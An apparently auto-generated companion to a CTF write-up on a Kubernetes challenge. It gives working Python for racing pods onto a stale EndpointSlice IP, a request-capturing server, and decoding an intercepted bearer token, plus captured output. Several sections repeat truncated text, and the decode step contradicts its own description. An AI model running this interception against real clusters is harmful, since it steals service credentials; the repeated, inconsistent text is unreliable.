# NetShare

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DC1E8857B89B0D54`
> Repository: hax1ng/r3ctf-2026-writeups
> Original path: web/NetShare.md
> Source: https://github.com/hax1ng/r3ctf-2026-writeups/blob/9fba9f3c4edbdf007c3b05ae0144795728fbf69e/web/NetShare.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

The tenant namespace has strict PodSecurity (restricted:latest) plus a custom ValidatingAdmissionPolicy. The only allowed image is python:3.11-alpine, imagePullPolicy: Never, no volume mounts (no ConfigMaps/Secrets/projected), no service account token auto-mount, no probes or lifecycle hooks, container must drop all capabilities and run as non-root. The full compliant pod spec looks like:

## Concept

This is a selectorless Service with a lagging EndpointSlice, and it's genuinely clever. Normally in Kubernetes, a Service finds its backend pods by matching labels (spec.selector). The Endpoints controller automatically tracks which pods match and updates an EndpointSlice accordingly — it's all automatic and near-instantaneous. But profile-query has spec.selector: null. That means Kubernetes does nothing automatically. The EndpointSlice is managed entirely by a custom endpoint-catalog-reconciler that uses curl to PUT the pod IP into the slice. Here's the problem: this reconciler is slow. When the customer pod is force-deleted and a new one spins up with a new IP, the EndpointSlice still poin

## Objective

The tenant namespace has strict PodSecurity (restricted:latest) plus a custom ValidatingAdmissionPolicy. The only allowed image is python:3.11-alpine, imagePullPolicy: Never, no volume mounts (no ConfigMaps/Secrets/projected), no service account token auto-mount, no probes or lifecycle hooks, container must drop all capabilities and run as non-root. The full compliant pod spec looks like:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Recon
- Initial Recon (command 2)
- Initial Recon (command 3)
- Step 1: Understand the race conditions

## Tools

curl, netcat, python, hashcat, docker

## Phases

### recon: Initial Recon

The kubeconfig authenticates us as service account system:serviceaccount:default:runtime-operator. First thing to do is check what we're actually allowed to do, using a SelfSubjectRulesReview (Kubernetes's built-in "what can I do?" API): The permissions turn out to be a very specific mix: In tenant-runtime — we can create, delete, get, list, and watch Pods. That means we can run arbitrary pods (within limits we'll discover). In customer-platform — read-only access to pods, services, endpoints, e

```python
import yaml, requests, urllib3
urllib3.disable_warnings()
c = yaml.safe_load(open('kubeconfig.yaml'))
server = c['clusters'][0]['cluster']['server']
tok = c['users'][0]['user']['token']
H = {'Authorization': 'Bearer ' + tok, 'Content-Type': 'application/json'}

# What can we do in customer-platform?
resp = requests.post(server + '/apis/authorization.k8s.io/v1/selfsubjectrulesreviews',
    headers=H, verify=False,
    json={'apiVersion': 'authorization.k8s.io/v1', 'kind': 'SelfSubjectRulesReview',
          'spec': {'namespace': 'customer-platform'}})
```

**Expected:** reveals: A pod named customer-profile-api- running python:3.

### recon: Initial Recon (command 2)

The kubeconfig authenticates us as service account system:serviceaccount:default:runtime-operator. First thing to do is check what we're actually allowed to do, using a SelfSubjectRulesReview (Kubernetes's built-in "what can I do?" API): The permissions turn out to be a very specific mix: In tenant-runtime — we can create, delete, get, list, and watch Pods. That means we can run arbitrary pods (within limits we'll discover). In customer-platform — read-only access to pods, services, endpoints, e

Documented artifact:
{"msg": "http.request", "method": "GET", "path": "/v1/cache/refresh/profile-snapshot",
 "status": 200, "remote_addr": "{target_ip}", "upstream": "profile-cache-refresh",
 "user_agent": "curl/8.21.0", "authenticated": true}

**Expected:** reveals: A pod named customer-profile-api- running python:3.

### recon: Initial Recon (command 3)

The kubeconfig authenticates us as service account system:serviceaccount:default:runtime-operator. First thing to do is check what we're actually allowed to do, using a SelfSubjectRulesReview (Kubernetes's built-in "what can I do?" API): The permissions turn out to be a very specific mix: In tenant-runtime — we can create, delete, get, list, and watch Pods. That means we can run arbitrary pods (within limits we'll discover). In customer-platform — read-only access to pods, services, endpoints, e

Documented artifact:
Service: profile-query
ClusterIP: {target_ip}
Port: 80 -> targetPort 8080
spec.selector: null   ← this is unusual

**Expected:** reveals: A pod named customer-profile-api- running python:3.

### analysis: Step 1: Understand the race conditions

First we need to monitor the state in real time. The key variables are: The current customer pod IP (cip) The IP registered in the EndpointSlice (es) When cip != es and cip is Running — the stale window is open When we observe cip != es and cip is Running, we know: a new pod exists at cip, the slice still points at the old es, and the old IP is free for us to claim.

```python
def customer():
    r = req('GET', '/api/v1/namespaces/customer-platform/pods')
    items = [p for p in r.json().get('items', [])
             if p['metadata']['name'].startswith('customer-profile-api-')]
    items.sort(key=lambda p: p['metadata'].get('creationTimestamp', ''), reverse=True)
    p = items[0]
    return p.get('status', {}).get('podIP'), p.get('status', {}).get('phase')

def endpoint():
    r = req('GET', '/apis/discovery.k8s.io/v1/namespaces/customer-platform/endpointslices/profile-query-registry')
    for ep in r.json().get('endpoints', []):
        if ep.get('addresses'): return ep['addresses'][0]
    return None
```

### analysis: Step 2: The blanket-burst grab

We can't directly control which IP Calico assigns us — it gives the lowest free IP in the block. The trick is the blanket-burst: create 9 pods simultaneously (the tenant quota is 10), and one of them will likely land on the freed stale IP. When a pod wins the stale IP, we delete the other 8 to free quota for the next round.

```python
def blanket_burst():
    burst = [nm() for _ in range(9)]   # generate 9 pod names
    with concurrent.futures.ThreadPoolExecutor(max_workers=9) as ex:
        list(ex.map(crepod, burst))    # create them all in parallel
    
    # Poll until one of them lands on the target IP
    got = None
    tt = time.time()
    while time.time() - tt < 22:
        mypods = {p[1]: p[0] for p in pods_all()
                  if p[0].startswith('h5-') and p[1] and not p[3]}
        if es in mypods:
            got = mypods[es]; break
        if endpoint() != es:   # slice already moved on
            break
        time.sleep(0.4)
```

### analysis: Step 3: The capturing HTTP server

The pod we create runs a tiny HTTP server embedded as a Python one-liner (everything must be inline since we can't mount volumes or ConfigMaps). It logs every raw request — headers, body, everything: The pod also needs specific labels to satisfy the admission policy and potentially match any ingress NetworkPolicy that protects the customer namespace. The magic labels turned out to be: Note: app.kubernetes.io/name=customer-profile-api is explicitly blocked by the admission policy ("the customer-p

```python
CODE = r'''
import socket, os, time, threading

ls = socket.socket()
ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
ls.bind(('0.0.0.0', 8080))
ls.listen(200)

def handle(conn, addr):
    data = b''
    while b'\r\n\r\n' not in data and len(data) < 65536:
        x = conn.recv(4096)
        if not x: break
        data += x
    # Print the ENTIRE raw request
    print('====CONN from %r====\n%s\n====END====' % (addr, data.decode('latin1')), flush=True)
    # Respond with a plausible snapshot
    conn.sendall(b'HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n...\r\n\r\n' + SNAP)
    conn.close()

while True:
    conn, addr = ls.accept()
    threading.Thread(target=handle, args=(conn, addr), daemon=True).start()
'''
```

### analysis: Step 3: The capturing HTTP server (command 2)

The pod we create runs a tiny HTTP server embedded as a Python one-liner (everything must be inline since we can't mount volumes or ConfigMaps). It logs every raw request — headers, body, everything: The pod also needs specific labels to satisfy the admission policy and potentially match any ingress NetworkPolicy that protects the customer namespace. The magic labels turned out to be: Note: app.kubernetes.io/name=customer-profile-api is explicitly blocked by the admission policy ("the customer-p

```python
labels = {
    'app': 'batch',
    'app.kubernetes.io/component': 'backend',
    'app.kubernetes.io/part-of': 'customer-platform',
}
```

### analysis: Step 4: Pod admission constraints

The tenant namespace has strict PodSecurity (restricted:latest) plus a custom ValidatingAdmissionPolicy. The only allowed image is python:3.11-alpine, imagePullPolicy: Never, no volume mounts (no ConfigMaps/Secrets/projected), no service account token auto-mount, no probes or lifecycle hooks, container must drop all capabilities and run as non-root. The full compliant pod spec looks like:

```python
sec = {
    'runAsNonRoot': True, 'runAsUser': 1000,
    'allowPrivilegeEscalation': False,
    'readOnlyRootFilesystem': True,
    'capabilities': {'drop': ['ALL']},
    'seccompProfile': {'type': 'RuntimeDefault'}
}
pod_spec = {
    'serviceAccountName': 'runtime-operator',
    'automountServiceAccountToken': False,
    'restartPolicy': 'Never',
    'terminationGracePeriodSeconds': 0,
    'containers': [{'name': 'api', 'image': 'python:3.11-alpine',
                    'imagePullPolicy': 'Never', 'workingDir': '/',
                    'command': ['python3', '-u', '-c', CODE],
                    'securityContext': sec, ...}]
}
```

### exploitation: Step 5: Decode the captured token

When the trusted client hits our pod, its request looks like: The svc.v1.. format is a service assertion. Split on ., take the middle part, base64url-decode it: There it is: service_proof = sk-458f65b6-ecd8-b8d2-7f79-2ddda3ba3c00.

Documented artifact:
GET /v1/cache/refresh/profile-snapshot HTTP/1.1
Host: profile-query.customer-platform.svc.cluster.local
User-Agent: curl/8.21.0
Authorization: Bearer svc.v1.eyJzdmMiOiJwcm9........
X-Tenant-ID: tenant-runtime
X-Service-Route: profile-cache-refresh

### exploitation: Step 5: Decode the captured token (command 2)

When the trusted client hits our pod, its request looks like: The svc.v1.. format is a service assertion. Split on ., take the middle part, base64url-decode it: There it is: service_proof = sk-458f65b6-ecd8-b8d2-7f79-2ddda3ba3c00.

```python
import base64, json
token = <REDACTED_SECRET>"
parts = token.split('.')
payload_b64 = parts[2]
# add padding
payload_b64 += '=' * (4 - len(payload_b64) % 4)
payload = json.loads(base64.urlsafe_b64decode(payload_b64))
print(payload)
# -> {'svc': 'profile-cache-refresh', 'scope': 'profile.read',
#     'service_proof': 'sk-458f65b6-ecd8-b8d2-7f79-2ddda3ba3c00', ...}
```

### analysis: Running It

The main loop in hijack5.py watches for the stale window and fires the burst when it opens: Decode that base64url payload and we get service_proof: sk-458f65b6-ecd8-b8d2-7f79-2ddda3ba3c00. Submit <REDACTED_FLAG> to the platform and it's accepted.

Documented artifact:
STATE 14:03:11 cust {target_ip} Running slice {target_ip} nmine 0
STATE 14:04:17 cust {target_ip} Running slice {target_ip} nmine 0  ← window opens
GRABBED h5-04317-3 {target_ip} cust {target_ip}
HOLD_TARGET h5-04317-3 {target_ip}

######## CAPTURE on h5-04317-3 ########
====CONN 14:04:19 from ('{target_ip}', 49382)====
GET /v1/cache/refresh/profile-snapshot HTTP/1.1
Host: profile-query.customer-platform.svc.cluster.local
User-Agent: curl/8.21.0
Accept: */*
Authorization: Bearer svc.v1.eyJzdmMiOiJwcm9maWxlLWNhY2hlLXJlZnJlc2giLCJzY29wZSI6InByb2ZpbGUucmVhZCIsInNlcnZpY2VfcHJvb2YiOiJzay00NThmNjViNi1lY2Q4LWI4ZDItN2Y3OS0yZGRkYTNiYTNjMDAifQ.HMAC_SIG
X-Request-ID: 3f8a1c...
X-Tenant-ID: tenant-runtime
X-Service-Route: profile-cache-refresh
====END (bodylen=0)====
######## END ########

## Lessons Learned

- The core technique — Kubernetes selectorless-service EndpointSlice hijacking: When a Service has spec.selector: null, Kubernetes doesn't maintain its endpoints automatically.
- A manually-managed EndpointSlice updated by a slow reconciler creates a window where the registered IP belongs to a dead pod.
- If you can create pods in a namespace sharing the same Calico IP block, you can race a controlled pod onto that freed IP and intercept traffic intended for the real backend — including any bearer tokens carried by trusted periodic clients.
- The "blanket-burst" grab works: Calico allocates the lowest free IP in a node's block.
- By creating ~9 pods simultaneously right after observing the stale window, you cover enough of the available address space to have a good chance of landing on the specific target IP.
- The race window here was 15-30 seconds — plenty of time.

## Source

- Repository: `hax1ng/r3ctf-2026-writeups`
- Path: `web/NetShare.md`
- Commit: `9fba9f3c4edbdf007c3b05ae0144795728fbf69e`
- URL: https://github.com/hax1ng/r3ctf-2026-writeups/blob/9fba9f3c4edbdf007c3b05ae0144795728fbf69e/web/NetShare.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
